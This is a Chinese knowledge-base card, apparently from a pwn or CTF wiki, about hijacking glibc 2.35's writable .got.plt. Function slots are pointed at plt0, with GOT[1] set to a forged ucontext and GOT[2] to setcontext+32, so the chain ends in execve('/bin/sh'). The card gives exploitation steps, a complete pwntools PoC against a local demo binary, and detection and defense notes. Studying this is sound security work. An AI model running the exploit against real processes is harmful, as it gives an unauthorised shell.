---
id: binary-pwn-libc-got-plt0-setcontext-ucontext-rce
title: libc GOT 进阶：strchrnul.got 填 plt0，改 GOT[1]/GOT[2] 跳 setcontext+32 并在 GOT 区伪造 ucontext 执行 execve
type: scenario
domain: binary
path: binary/pwn
technique: libc-got-plt0-got1-got2-setcontext-ucontext-execve
tags:
- binary
- pwn
- got
- plt
- libc
- setcontext
- ucontext
- arbitrary-write
- relro
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1125
  verified_at: '2026-12-13T06:49:28+08:00'
  notes: 已对照原文与12张图片核对；图02 libc Partial RELRO、图03 .got/.got.plt 可写、图06 plt0 push qword_21A008/bnd jmp qword_21A010、图09-12 gdb 写入与跳转均与卡内一致；setcontext+32 的 pop rdx 与其后 ucontext 字段偏移逐项核对；未在本机复跑 pwn
url: /docs/binary/pwn/binary-pwn-libc-got-plt0-setcontext-ucontext-rce/
draft: false
kb_aliases:
- libc GOT hijack
- libc GOT 劫持
- plt0 setcontext
- strchrnul.got 劫持
- GOT[1] push GOT[2] jmp
- ucontext 伪造
- setcontext+32
---

## 一句话结论

主程序 Full RELRO 并不保护 libc 自身：glibc 2.35 的 libc 仍是 Partial RELRO，其 `.got.plt` 可写且内部调用（如 `printf` → `strchrnul`）会经过 libc 自己的 PLT/GOT；只要有一次指向 libc GOT 区的任意写，就可以把函数 GOT 槽批量改成 `plt0`，并把 `plt0` 使用的 `GOT[1]` 设为伪造 ucontext 地址、`GOT[2]` 设为 `setcontext+32`，触发任意 libc PLT 调用时由 `plt0` push 上下文指针并跳入 setcontext，最终按 ucontext 中的 `rdi=/bin/sh`、`rip=execve` 执行命令。

## 原理

- **libc 自己的 PLT/GOT**：libc 内部函数也会调用其它 libc 函数；在 Partial RELRO 构建中这些调用通过 libc 的 `.got.plt` 槽间接跳转。样例中 `printf` 最终调用 `strchrnul`，其 `strchrnul.plt` 首指令是 `bnd jmp qword ptr [rip+...]`，目标地址来自可写的 `strchrnul.got`。
- **plt0 的两个可控 GOT 槽**：libc 的 `plt0` 形式为
  `push cs:qword_21A008`（GOT[1]）;
  `bnd jmp cs:qword_21A010`（GOT[2]）。
  其中 GOT[1] 的 push 值会成为后续 gadget 的栈顶，GOT[2] 决定跳转目标；两者都在 `.got.plt` 起始处，和函数 GOT 槽在同一可写区域。
- **一次连续写完成三件事**：从 `got+8`（GOT[1]）开始写一块数据：
  1. `GOT[1] = context_dest`：伪造 ucontext 的地址，`plt0` 会把它 push 到栈顶；
  2. `GOT[2] = setcontext+32`：`plt0` 的 jmp 目标；`setcontext+32` 处通常是 `pop rdx; ...`，正好弹出 `GOT[1]` 压入的指针；
  3. 后续所有函数 GOT 槽填 `plt0`：任一经 PLT 的 libc 调用都会回到 `plt0`，包括触发用的 `strchrnul.got`。
- **setcontext 恢复上下文**：`setcontext+32` 以 `rdx = context_dest` 为基址，从 `[rdx+偏移]` 恢复 r8/r9/r12-r15/rdi/rsi/rbp/rbx/rdx/rcx/rsp，并把 `[rdx+0xA8]` push 后 `ret`；因此把 `rdi` 指向 `/bin/sh`、`rsp` 指向可写位置、`rip`（`0xA8`）设为 `execve`，即可在 `ret` 时执行 `execve("/bin/sh",0,0)`。`[rdx+0xE0]`/`[rdx+0x1C0]` 是 fldenv/ldmxcsr 相关字段，需要填合法可读地址与合理值（如 `0x1F80`）。
- **为什么 context 放在 GOT 区**：同一块任意写可以覆盖 GOT 槽并在其后放置 ucontext，避免额外写原语；`context_dest = got + 8 + 0x10 + got_count*8` 即跳过 GOT[1]/GOT[2] 与全部函数槽后的位置。
- **保护边界**：若目标 libc 也启用 Full RELRO/`-z now`，`.got.plt` 只读，攻击不成立；setcontext 偏移、ucontext 各字段偏移、GOT 槽数量随 libc 版本变化，需要按目标 libc 重新确认。

## 触发条件

- 已获得 libc 基址泄漏（GOT 泄漏、`environ`、格式化字符串等）与一次可写到 libc `.got.plt` 区域的任意写（堆 UAF/溢出、任意地址写等）。
- 目标 libc 为 Partial RELRO（如 Ubuntu 22.04 的 glibc 2.35），`.got.plt` 可写且内部调用经过 libc PLT。
- 知道目标 libc 的 `DT_PLTGOT`、`.plt` 基址、`setcontext` 偏移与 ucontext 字段偏移；目标可执行 `execve("/bin/sh")`。

## 利用步骤

1. 泄漏 libc 基址；从 libc ELF 取 `DT_PLTGOT` 与 `.plt` 的 `sh_addr`：
   `got = libc.address + dynamic_value_by_tag("DT_PLTGOT")`，
   `plt0 = libc.address + .plt.sh_addr`。
2. 计算写入起点 `write_dest = got + 8`（GOT[1]），统计需要覆盖的函数 GOT 槽数量 `got_count`（示例 0x36），计算 `context_dest = write_dest + 0x10 + got_count*8`。
3. 按目标 libc 构造 ucontext：`rdi=/bin/sh`、`rsp=environ+8`、`0xA8=execve`、`0xE0=context_dest`、`0x1C0=0x1F80`，其余寄存器填 0/合法值。
4. 组装 `payload = flat(context_dest, setcontext+32, [plt0]*got_count, ucontext)`，用任意写把 payload 写到 `write_dest`。
5. 触发一次经过 libc PLT 的调用（如再次调用 `printf`，其内部会经 `strchrnul.got`）；`strchrnul.got` 已被填为 `plt0` → push `context_dest` → jmp `setcontext+32` → 执行 `execve`。
6. 若一次未成功，检查：GOT 区是否可写、`got_count` 是否覆盖到 `strchrnul` 槽、ucontext 偏移与 setcontext 版本是否匹配。

## PoC

```python
from pwn import *
context(arch="amd64", os="linux")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")   # 2.35 Partial RELRO 样例
io = process("./demo")

# 1) 泄漏 printf 地址得到 libc base
libc.address = int(io.recv(14), 16) - libc.sym["printf"]

got = libc.address + libc.dynamic_value_by_tag("DT_PLTGOT")
plt0 = libc.address + libc.get_section_by_name(".plt").header.sh_addr
write_dest = got + 8
got_count = 0x36
context_dest = write_dest + 0x10 + got_count * 8

# 2) 伪造 ucontext
ucontext = flat({
    0x28: libc.sym["environ"] + 8,      # r8
    0x30: 0,                            # r9
    0x48: 0, 0x50: 0, 0x58: 0, 0x60: 0, # r12-r15
    0x68: next(libc.search(b"/bin/sh")),# rdi
    0x70: 0,                            # rsi
    0x78: 0, 0x80: 0,                   # rbp/rbx
    0x88: 0,                            # rdx
    0x98: 0,                            # rcx
    0xA0: libc.sym["environ"] + 8,      # rsp
    0xA8: libc.sym["execve"],           # rip
    0xE0: context_dest,                 # fldenv 指针
    0x1C0: 0x1F80,                      # ldmxcsr
}, filler=b"\x00", word_size=64)

payload = flat(context_dest, libc.sym["setcontext"] + 32, [plt0] * got_count, ucontext)

# 3) 任意写：目标地址 + 长度 + 数据
io.send(p64(write_dest)); io.send(p64(len(payload))); io.send(payload)
io.interactive()
```

## 变体与关联

- **简单 libc GOT 槽覆盖**：把单个函数槽（如 `strlen`）改成 one_gadget，见 [[binary-pwn-libc-got-plt-hijack-full-relro-bypass]]；本卡是 plt0/GOT[1]/GOT[2]/setcontext 的完整上下文链。
- **其它触发函数**：任意会经 libc PLT 调用的函数（`printf`、`puts`、`memcpy` 等）都可触发；只要对应 GOT 槽已被填 `plt0`。
- **setcontext 变体**：不同 libc 版本的 gadget 起始寄存器不同（可能不是 `pop rdx`），需要按 `setcontext+偏移` 重新找；也可用 `longjmp`/`__libc_start_main` 等上下文恢复 gadget 替代。
- **保护**：libc Full RELRO/`-z now` 会使该页只读；静态链接/musl 没有同样的 libc PLT；CFI/Shadow Stack 会阻断。
- **边界**：payload 必须落在可写映射内；`got_count` 过小会漏掉目标 GOT 槽；ucontext 中 `fldenv` 指针必须可读，否则 setcontext 早期崩溃。

## 检测与防御

- 检测：libc `.got.plt` 区域出现异常写入、多个函数 GOT 槽同时指向 `.plt` 基址、`setcontext` 附近出现来自 `plt0` 的控制流。
- 防御：对 libc 也启用 Full RELRO/`-z now`；开启 CFI/Shadow Stack；禁止将可写 GOT 暴露给任意写原语；监控 `/proc/pid/maps` 中 libc 页权限。
- 该攻击依赖任意写与 libc 基址泄漏，根本修复是消除内存破坏漏洞。
